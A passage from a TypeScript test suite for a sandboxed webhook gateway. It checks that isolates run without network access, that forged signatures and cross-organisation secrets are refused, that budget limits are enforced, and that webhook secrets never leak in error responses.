      expect(config.limits).toEqual({
        cpuMs: GATEWAY_WEBHOOK_DEFAULT_CPU_MS,
        subRequests: GATEWAY_WEBHOOK_SUB_REQUESTS,
      });
      expect(config.limits.subRequests).toBe(0);
      expect(config.globalOutbound).toBe(DISABLED_GLOBAL_OUTBOUND);
      expect(config.globalOutbound).toBe(EXPECTED_NULL);
      expect(JSON.stringify(config.globalOutbound)).toBe("null");
      expect(isGlobalOutboundDisabled(config.globalOutbound)).toBe(true);
    }

    // Isolate body contains ONLY the webhook fields & target webhook secret (no OAuth tokens, no DB handles).
    const maybeBody = Option.fromUndefinedOr(capturedIsolateBodies[0]);
    expect(Option.isSome(maybeBody)).toBe(true);
    if (Option.isSome(maybeBody) && Predicate.isObject(maybeBody.value)) {
      expect(Object.keys(maybeBody.value).sort()).toEqual(["connector", "deliveryId", "headers", "rawBodyBase64", "webhookSecret"]);
      expect(Predicate.hasProperty(maybeBody.value, "webhookSecret") && maybeBody.value.webhookSecret).toBe(WEBHOOK_SECRET);
    }

    expect(convexDeliveries.length).toBe(1);
    const maybeDelivery = Option.fromUndefinedOr(convexDeliveries[0]);
    expect(Option.isSome(maybeDelivery)).toBe(true);
    if (Option.isSome(maybeDelivery)) {
      expect(maybeDelivery.value.deliveryId).toBe("deliv-verified-1");
      expect(maybeDelivery.value.maybeOrganizationUuid).toEqual(Option.some(ORG_A_UUID));
      expectWireEqual(maybeDelivery.value.events, [SAMPLE_WEBHOOK_EVENT]);
    }
  });

  test("drops forged webhook payloads with HTTP 401 and 0 Convex calls while preserving zero-network isolate settings", async () => {
    const WEBHOOK_SECRET = "whsec_real_signing_secret";
    const payloadBytes = new TextEncoder().encode(JSON.stringify({ evil: true }));
    let convexCalls = 0;

    const loader: DynamicWorkerLoader = {
      get: (_isolateKey, getConfig) => ({
        getEntrypoint: () => ({
          fetch: async () => {
            const config = await getConfig();
            expect(config.limits.subRequests).toBe(0);
            expect(config.globalOutbound).toBe(EXPECTED_NULL);
            expect(Object.keys(config.env)).toEqual([]);
            return new Response(JSON.stringify({ status: "forged" }), { status: 200 });
          },
        }),
      }),
    };

    const result = await invokeSandboxedWebhookReceive({
      loader,
      bundle: GITHUB_BUNDLE,
      connector: "github",
      maybeOrganizationUuid: Option.some(ORG_A_UUID),
      deliveryId: "deliv-forged-1",
      headers: new Headers({ "X-Hub-Signature-256": "sha256=deadbeef" }),
      rawBody: payloadBytes,
      resolveWebhookSecret: async () =>
        Option.some({
          connector: "github",
          maybeOrganizationUuid: Option.some(ORG_A_UUID),
          secret: WEBHOOK_SECRET,
        }),
      deliverVerifiedEvents: async () => {
        convexCalls += 1;
        return { ok: true };
      },
      maybeBudgetPort: Option.none(),
      maybeCpuMs: Option.some(15),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });

    expect(result).toEqual({
      status: "forged",
      httpStatus: 401,
      error: "invalid_webhook_signature",
      forwardedCount: 0,
    });
    expect(JSON.stringify(result)).not.toContain(WEBHOOK_SECRET);
    expect(convexCalls).toBe(0);
  });

  test("refuses cross-org webhook secrets, budget exhaustion, and isolate exceptions with 0 Convex calls and zero secret leaks", async () => {
    let loaderCalls = 0;
    let convexCalls = 0;
    const payloadBytes = new TextEncoder().encode("{}");

    // 1. Cross-org webhook secret returned -> 403 refusal, 0 loader, 0 Convex calls.
    const crossOrgSecretRes = await invokeSandboxedWebhookReceive({
      loader: {
        get: () => {
          loaderCalls += 1;
          throw new Error("must not load");
        },
      },
      bundle: GITHUB_BUNDLE,
      connector: "github",
      maybeOrganizationUuid: Option.some(ORG_A_UUID),
      deliveryId: "deliv-cross-org",
      headers: new Headers(),
      rawBody: payloadBytes,
      resolveWebhookSecret: async () =>
        Option.some({
          connector: "github",
          maybeOrganizationUuid: Option.some(ORG_B_UUID),
          secret: "whsec_org_b_secret",
        }),
      deliverVerifiedEvents: async () => {
        convexCalls += 1;
        return { ok: true };
      },
      maybeBudgetPort: Option.none(),
      maybeCpuMs: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(crossOrgSecretRes).toEqual({
      status: "refused",
      httpStatus: 403,
      error: "webhook_tenant_mismatch",
      forwardedCount: 0,
    });
    expect(JSON.stringify(crossOrgSecretRes)).not.toContain("whsec_org_b_secret");
    expect(loaderCalls).toBe(0);
    expect(convexCalls).toBe(0);

    // 2. Exhausted webhook budget -> 429 before secret lookup, 0 loader, 0 Convex calls.
    let secretLookups = 0;
    const zeroBudget = createInMemoryGatewayBudgetPort({ maxCallsPerWindow: 0, windowMs: 60_000 });
    const throttledRes = await invokeSandboxedWebhookReceive({
      loader: {
        get: () => {
          loaderCalls += 1;
          throw new Error("must not load");
        },
      },
      bundle: GITHUB_BUNDLE,
      connector: "github",
      maybeOrganizationUuid: Option.some(ORG_A_UUID),
      deliveryId: "deliv-throttled",
      headers: new Headers(),
      rawBody: payloadBytes,
      resolveWebhookSecret: async () => {
        secretLookups += 1;
        return Option.none();
      },
      deliverVerifiedEvents: async () => {
        convexCalls += 1;
        return { ok: true };
      },
      maybeBudgetPort: Option.some(zeroBudget),
      maybeCpuMs: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(throttledRes.status).toBe("budget_exceeded");
    if (throttledRes.status === "budget_exceeded") {
      expect(throttledRes.httpStatus).toBe(429);
      expect(throttledRes.forwardedCount).toBe(0);
    }
    expect(secretLookups).toBe(0);
    expect(loaderCalls).toBe(0);
    expect(convexCalls).toBe(0);

    // 3. Isolate crashes with webhook secret in error -> sanitized 502, 0 Convex calls, zero secret leak.
    const crashRes = await invokeSandboxedWebhookReceive({
      loader: {
        get: () => ({
          getEntrypoint: () => ({
            fetch: async () => {
              throw new Error("isolate OOM whsec_never_leak_this");
            },
          }),
        }),
      },
      bundle: GITHUB_BUNDLE,
      connector: "github",
      maybeOrganizationUuid: Option.some(ORG_A_UUID),
      deliveryId: "deliv-crash",
      headers: new Headers(),
      rawBody: payloadBytes,
      resolveWebhookSecret: async () =>
        Option.some({
          connector: "github",
          maybeOrganizationUuid: Option.some(ORG_A_UUID),
          secret: "whsec_never_leak_this",
        }),
      deliverVerifiedEvents: async () => {
        convexCalls += 1;
        return { ok: true };
      },
      maybeBudgetPort: Option.none(),
      maybeCpuMs: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(crashRes).toEqual({
      status: "error",
      httpStatus: 502,
      error: "webhook_isolate_failed",
      forwardedCount: 0,
    });
    expect(JSON.stringify(crashRes)).not.toContain("whsec_never_leak_this");
    expect(convexCalls).toBe(0);
  });
});
